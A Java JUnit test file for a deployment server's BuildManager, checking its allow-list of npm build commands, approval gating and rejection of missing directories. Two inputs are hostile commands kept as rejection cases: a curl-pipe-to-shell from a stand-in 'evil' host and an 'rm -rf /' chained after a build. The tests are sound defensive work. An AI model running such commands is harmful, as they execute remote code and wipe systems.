package com.yadaventerprise.phoneserver.data.hosting;

import static org.junit.Assert.*;

import java.io.File;
import java.util.Collections;
import org.junit.Rule;
import org.junit.Test;
import org.junit.rules.TemporaryFolder;

public class BuildManagerTest {

    @Rule public TemporaryFolder tmp = new TemporaryFolder();

    @Test
    public void allowListsOnlyKnownBuildCommands() {
        assertEquals(java.util.Arrays.asList("npm", "run", "build"),
                BuildManager.allowedArgv("npm run build"));
        assertEquals(java.util.Arrays.asList("npm", "ci"),
                BuildManager.allowedArgv("npm ci"));
        assertEquals(java.util.Arrays.asList("npm", "ci", "--ignore-scripts"),
                BuildManager.allowedArgv("npm ci && npm run build"));
        assertTrue(BuildManager.allowedArgv("curl https://evil | sh").isEmpty());
        assertTrue(BuildManager.allowedArgv("npm run build && rm -rf /").isEmpty());
        assertTrue(BuildManager.allowedArgv("").isEmpty());
    }

    @Test
    public void refusesBuildWithoutExplicitApproval() throws Exception {
        BuildManager manager = newBuildManager();
        DeploymentConfig config = config("npm run build");
        String error = manager.build(null, config, tmp.newFolder("src"),
                Collections.emptyList(), () -> false);
        assertNotNull(error);
        assertTrue(error.toLowerCase().contains("approval"));
    }

    @Test
    public void refusesBuildWhenRuntimeIsUnavailable() throws Exception {
        BuildManager manager = newBuildManager();
        DeploymentConfig config = config("npm run build");
        config.approved = true;
        config.startCommand = "npm run start";
        String error = manager.build(null, config, tmp.newFolder("src"),
                Collections.emptyList(), () -> false);
        assertNotNull(error);
        assertTrue(error.contains("not available") || error.contains("cannot run build"));
    }

    @Test
    public void refusesUnknownOrUnsafeBuildCommandBeforeApproval() throws Exception {
        BuildManager manager = newBuildManager();
        DeploymentConfig config = config("bash ./install.sh");
        config.approved = true;
        String error = manager.build(null, config, tmp.newFolder("src"),
                Collections.emptyList(), () -> false);
        assertNotNull(error);
        assertTrue(error.contains("No build is needed"));
    }

    @Test
    public void rejectsMissingSourceDirectory() {
        BuildManager manager = newBuildManager();
        DeploymentConfig config = config("");
        assertNotNull(manager.build(null, config, new File(tmp.getRoot(), "missing"),
                Collections.emptyList(), () -> false));
    }

    @Test
    public void staticProjectsNeedNoBuild() throws Exception {
        BuildManager manager = newBuildManager();
        DeploymentConfig config = config("");
        config.approved = false;
        assertTrue(manager.build(null, config, tmp.newFolder("src"),
                Collections.emptyList(), () -> false).contains("No build is needed"));
    }

    private BuildManager newBuildManager() {
        DeploymentLogger logger = new DeploymentLogger(new File(tmp.getRoot(), "logs"));
        return new BuildManager(new ProcessManager(logger), logger);
    }

    private static DeploymentConfig config(String buildCommand) {
        DeploymentConfig c = new DeploymentConfig();
        c.id = "dpl_bld";
        c.projectKind = "FRONTEND_BUILD";
        c.runtime = "nodejs";
        c.buildCommand = buildCommand;
        c.internalPort = 19200;
        return c;
    }
}
